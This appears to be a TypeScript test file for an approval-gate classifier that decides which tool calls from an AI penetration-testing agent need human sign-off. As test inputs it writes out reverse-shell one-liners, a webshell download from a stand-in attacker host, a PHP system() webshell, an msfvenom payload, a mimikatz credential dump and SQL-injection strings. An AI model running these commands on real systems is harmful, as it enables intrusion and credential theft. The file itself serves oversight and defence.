import { describe, expect, test } from "bun:test"
import { classifyToolCallForGate } from "./tool-classify"

// 精简审批闸门分类器 —— 决定 tool_call 是否发起 host_bridge 审批往返。
// proof HTML 的两条路径由此决定：
//   - upload_webshell（授权内）→ gate=true → 弹审批
//   - 越权 nmap → gate=false（不闸），由 scope-guard 在 approval-gate 之前硬阻断

describe("classifyToolCallForGate — ungated tools", () => {
    test("read/grep/find/ls never gate", () => {
        expect(classifyToolCallForGate("read", { path: "/etc/passwd" }).gate).toBe(false)
        expect(classifyToolCallForGate("grep", { pattern: "x" }).gate).toBe(false)
        expect(classifyToolCallForGate("find", { path: "/" }).gate).toBe(false)
        expect(classifyToolCallForGate("ls", { path: "." }).gate).toBe(false)
    })
    test("orchestration tools never gate", () => {
        expect(classifyToolCallForGate("spawn_sub_agent", { task: "x" }).gate).toBe(false)
        expect(classifyToolCallForGate("submit_sub_agent_output", {}).gate).toBe(false)
        expect(classifyToolCallForGate("document_finding", {}).gate).toBe(false)
    })
})

describe("classifyToolCallForGate — upload_webshell", () => {
    test("always gates as critical/webshell_upload (proof HTML approval path)", () => {
        const d = classifyToolCallForGate("upload_webshell", { target_url: "http://target.local/up.php", payload: "s.php" })
        expect(d.gate).toBe(true)
        expect(d.classification).toBe("critical")
        expect(d.category).toBe("webshell_upload")
        expect(d.reason).toContain("target.local")
    })
})

describe("classifyToolCallForGate — bash", () => {
    test("pure readonly not gated", () => {
        expect(classifyToolCallForGate("bash", { command: "cat /etc/passwd" }).gate).toBe(false)
        expect(classifyToolCallForGate("bash", { command: "netstat -an" }).gate).toBe(false)
        expect(classifyToolCallForGate("bash", { command: "whoami" }).gate).toBe(false)
    })
    test("in-scope nmap NOT gated (越权由 scope-guard 管)", () => {
        const d = classifyToolCallForGate("bash", { command: "nmap -sV target.local" })
        expect(d.gate).toBe(false)
    })
    test("restricted patterns (mimikatz/dcsync) gate critical", () => {
        const d = classifyToolCallForGate("bash", { command: "mimikatz sekurlsa::logonpasswords" })
        expect(d.gate).toBe(true)
        expect(d.classification).toBe("critical")
    })
    test("reverse shell patterns gate critical", () => {
        expect(classifyToolCallForGate("bash", { command: "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1" }).gate).toBe(true)
        expect(classifyToolCallForGate("bash", { command: "nc -lvnp 4444" }).gate).toBe(true)
        expect(classifyToolCallForGate("bash", { command: "mkfifo /tmp/f && cat /tmp/f | /bin/sh -i 2>&1 | nc 1.2.3.4 4444 > /tmp/f" }).gate).toBe(true)
    })
    test("persistence patterns gate critical", () => {
        expect(classifyToolCallForGate("bash", { command: "crontab -e" }).gate).toBe(true)
        expect(classifyToolCallForGate("bash", { command: "systemctl enable --now backdoor.service" }).gate).toBe(true)
    })
    test("privilege escalation writes gate critical", () => {
        expect(classifyToolCallForGate("bash", { command: "chmod 4755 /bin/bash" }).gate).toBe(true)
        expect(classifyToolCallForGate("bash", { command: "chown root:root /tmp/escalator" }).gate).toBe(true)
    })
    test("payload compilation gates critical", () => {
        expect(classifyToolCallForGate("bash", { command: "msfvenom -p php/meterpreter_reverse_tcp LHOST=x LPORT=4444 -f raw" }).gate).toBe(true)
        expect(classifyToolCallForGate("bash", { command: "gcc -o exploit exploit.c" }).gate).toBe(true)
    })
    test("webshell drop to webroot gates critical", () => {
        expect(classifyToolCallForGate("bash", { command: "curl -o /var/www/html/sh.php http://attacker/sh.php" }).gate).toBe(true)
        expect(classifyToolCallForGate("bash", { command: "echo '<?php system($_GET[0]);' > /var/www/html/x.php" }).gate).toBe(true)
    })
    test("sqlmap os-shell gates critical", () => {
        expect(classifyToolCallForGate("bash", { command: "sqlmap -u http://t/?id=1 --os-shell" }).gate).toBe(true)
    })
    // ── sqlmap 全量覆盖（手动 solver SQLi 的最常见形态，旧版只闸 os-shell 漏掉 --batch/--dump）──
    test("sqlmap --batch gates critical（手动 solver 让 agent 做 SQLi 的典型命令）", () => {
        const d = classifyToolCallForGate("bash", { command: "sqlmap -u http://t/?id=1 --batch" })
        expect(d.gate).toBe(true)
        expect(d.classification).toBe("critical")
        expect(d.category).toBe("payload_delivery")
    })
    test("sqlmap --batch --dump gates critical", () => {
        const d = classifyToolCallForGate("bash", { command: "sqlmap -u http://t/?id=1 --batch --dump" })
        expect(d.gate).toBe(true)
        expect(d.classification).toBe("critical")
    })
    // ── curl 携带注入 payload 打向目标（手动 solver 直接打注入的另一形态）──
    test("curl UNION SELECT 注入 gates critical", () => {
        const d = classifyToolCallForGate("bash", { command: "curl 'http://t/?id=1 UNION SELECT 1,2,3--'" })
        expect(d.gate).toBe(true)
        expect(d.classification).toBe("critical")
        expect(d.category).toBe("payload_delivery")
    })
    test("curl OR 1=1 注入 gates critical", () => {
        const d = classifyToolCallForGate("bash", { command: 'curl -X POST http://t/api -d "id=1\' OR \'1\'=\'1"' })
        expect(d.gate).toBe(true)
        expect(d.classification).toBe("critical")
    })
    test("ordinary commands not gated", () => {
        expect(classifyToolCallForGate("bash", { command: "curl http://target.local/" }).gate).toBe(false)
        expect(classifyToolCallForGate("bash", { command: "ls -la" }).gate).toBe(false)
    })
})

describe("classifyToolCallForGate — write/edit", () => {
    test("write to webroot gates", () => {
        expect(classifyToolCallForGate("write", { path: "/var/www/html/sh.php", content: "x" }).gate).toBe(true)
        expect(classifyToolCallForGate("write", { path: "/srv/notes.txt", content: "x" }).gate).toBe(true)
    })
    test("write to .php/.jsp gates", () => {
        expect(classifyToolCallForGate("edit", { path: "/tmp/x.php", content: "x" }).gate).toBe(true)
    })
    test("write with restricted content gates", () => {
        const d = classifyToolCallForGate("write", { path: "/tmp/script.sh", content: "mimikatz sekurlsa::logonpasswords" })
        expect(d.gate).toBe(true)
        expect(d.classification).toBe("critical")
    })
    test("benign write not gated", () => {
        expect(classifyToolCallForGate("write", { path: "/tmp/notes.md", content: "# notes" }).gate).toBe(false)
    })
    test("empty command not gated", () => {
        expect(classifyToolCallForGate("bash", { command: "" }).gate).toBe(false)
        expect(classifyToolCallForGate("bash", {}).gate).toBe(false)
    })
    test("unknown tool conservatively not gated", () => {
        expect(classifyToolCallForGate("some_new_tool", { x: 1 }).gate).toBe(false)
    })
})
